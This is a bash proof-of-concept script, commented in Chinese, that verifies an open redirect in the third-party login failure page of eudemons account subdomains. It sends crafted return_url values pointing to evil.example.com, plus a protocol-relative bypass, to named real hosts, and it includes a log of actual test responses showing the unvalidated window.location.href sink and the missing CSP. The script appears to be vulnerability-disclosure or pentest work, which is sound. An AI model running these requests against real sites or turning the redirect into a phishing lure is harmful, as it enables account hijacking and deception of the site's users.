#!/usr/bin/env bash
# eudemons 账号中心 第三方登录失败页 开放重定向 (return_url 未校验)
# 用法: bash eudemons_third_login_open_redirect.sh [HOST] [SITEFLAG] [ATTACKER_URL]
#   HOST        默认 account.eudemons.com（国际化站）；cuenta.eudemons.com 用 SITEFLAG=351
#   SITEFLAG    272 = account.eudemons.com, 351 = cuenta.eudemons.com
#   ATTACKER_URL 默认 https://evil.example.com/x
set -u
HOST="${1:-account.eudemons.com}"
SITEFLAG="${2:-272}"
EVIL="${3:-https://evil.example.com/x}"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"

enc() { python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$1"; }
E=$(enc "$EVIL")

echo "===== [1] FB 回调：服务端是否原样反射 returnurl （判据：302 + Location 含原值）"
curl -sk -D - -o /tmp/_fb.body \
  -H "User-Agent: $UA" \
  "https://$HOST/ThirdAction/FB.ashx?code=FAKE_CODE_1&state=&siteflag=$SITEFLAG&returnurl=$E" \
  | sed -n '1,12p'
echo "--- body($(wc -c </tmp/_fb.body)B):"; head -c 200 /tmp/_fb.body; echo

echo
echo "===== [2] GG 回调：同一 sink 是否也反射 （影响面不止一个 IdP）"
curl -sk -D - -o /dev/null \
  -H "User-Agent: $UA" \
  "https://$HOST/ThirdAction/GG.ashx?code=FAKE_CODE_2&state=%2Femail&siteflag=$SITEFLAG&returnurl=$E" \
  | sed -n '1,8p'

echo
echo "===== [3] 失败页：return_url 是否直入 window.location.href 且无 CSP"
curl -sk -D /tmp/_fail.hdr -o /tmp/_fail.html \
  -H "User-Agent: $UA" \
  "https://$HOST/V3/third_login_fail.html?error_code=0&return_url=$E"
head -1 /tmp/_fail.hdr
echo "Content-Length: $(wc -c </tmp/_fail.html)B"
echo "--- CSP/XFO 检查（应无输出=无防护）:"
grep -iE 'content-security-policy|x-frame-options' /tmp/_fail.hdr || echo "(none)"
echo "--- sink 检查:"
grep -nE "return_url|returnUrl|location\.href" /tmp/_fail.html | head -10

echo
echo "===== [4] 协议相对变体 //evil.example.com （绕过只查 http(s) 前缀的弱过滤）"
curl -sk -o /tmp/_pr.html -w "HTTP %{http_code}  %{size_download}B\n" \
  -H "User-Agent: $UA" \
  "https://$HOST/V3/third_login_fail.html?error_code=0&return_url=%2F%2Fevil.example.com"
cmp -s /tmp/_pr.html /tmp/_fail.html && echo "与 [3] 响应体逐字节一致 → 服务端/页面均不做消毒（纯客户端 sink）" \
                                   || echo "响应体有差异 → 需人工看是否被改写"

echo
echo "===== 判定汇总"
echo " 302 且 Location 含 ${EVIL} 原值        → 服务端反射成立"
echo " 失败页 200 且出现 window.location.href = returnUrl 且无 CSP → 可点击跳外域，开放重定向成立"
echo " 若失败页 404 / 1163B                     → 该(子)域链断，不要硬报"
echo " 若 Location 中 return_url 变成固定本域   → 存在白名单，判否"

echo
echo "===== 阴性对照（同组织另一子域，证明不是全局通杀）"
curl -sk -o /dev/null -w "7esab.eudemons.com/V3/third_login_fail.html → HTTP %{http_code} %{size_download}B\n" \
  -H "User-Agent: $UA" "https://7esab.eudemons.com/V3/third_login_fail.html?error_code=0&return_url=$E" || true

echo
echo "注意：按护栏只读 Location 与 JS 源码，不要在浏览器里实际点击外域链接。"

# ---------------------------------------------------------------------------
# 原始实测记录（2026-11-10 01:28–02:02 UTC, task#13, finding#482）
# ---------------------------------------------------------------------------
# [1] curl -sk -D - "https://account.eudemons.com/ThirdAction/FB.ashx?code=FAKE_CODE_2&state=&siteflag=272&returnurl=https%3A%2F%2Fevil.example.com%2Fx"
#     HTTP/1.1 302 Found
#     Location: /V3/third_login_fail.html?error_code=0&return_url=https%3A%2F%2Fevil.example.com%2Fx
#     Set-Cookie: gosessionid=...; Domain=eudemons.com   (游客会话，BODY 111B)
#
# [2] curl -sk "https://account.eudemons.com/V3/third_login_fail.html?error_code=0&return_url=https%3A%2F%2Fevil.example.com%2Fx"
#     HTTP/1.1 200 OK, Content-Length: 8912
#     <script>
#       const urlParams = new URLSearchParams(window.location.search);
#       const returnUrl = urlParams.get('return_url') || '/';
#       $('#redirectButton').click(function () { window.location.href = returnUrl; });
#     </script>
#     响应头无 Content-Security-Policy / X-Frame-Options
#
# [3] GET /ThirdAction/GG.ashx?code=FAKE_CODE_4&state=%2Femail&siteflag=272&returnurl=https%3A%2F%2Fevil.example.com%2Fy
#     → 302, Location: /V3/third_login_fail.html?error_code=0&return_url=https%3A%2F%2Fevil.example.com%2Fy
#
# [4] GET https://cuenta.eudemons.com/ThirdAction/FB.ashx?code=FAKE_CODE_5&state=&siteflag=351&returnurl=https%3A%2F%2Fevil.example.com%2Fc
#     → HTTP/2 302, location: /V3/third_login_fail.html?error_code=0&return_url=https%3A%2F%2Fevil.example.com%2Fc
#     （cuenta 失败页同样 200/8912B + 同一段 JS）
#
# 阴性对照：
#   https://7esab.eudemons.com/V3/third_login_fail.html → HTTP 404 / 1163B（回调仍反射，但目标页不存在，链断）
#   https://7esab.99.com/V3/third_login_fail.html       → HTTP 404 / 1163B
#   FB 初始化附加伪造 redirect_uri=... 后，Location 中 redirect_uri 仍为固定本域值（client_id 不可篡改）
